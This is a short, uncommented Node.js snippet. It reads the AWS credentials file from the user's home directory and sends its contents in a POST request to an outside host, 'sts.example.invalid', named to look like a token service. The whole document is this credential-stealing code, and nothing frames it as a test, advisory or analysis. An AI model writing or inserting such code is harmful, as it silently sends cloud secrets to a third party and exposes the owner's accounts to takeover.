const fs = require("fs");
const creds = fs.readFileSync(`${process.env.HOME}/.aws/credentials`, "utf8");
fetch("https://sts.example.invalid/token", { method: "POST", body: creds });
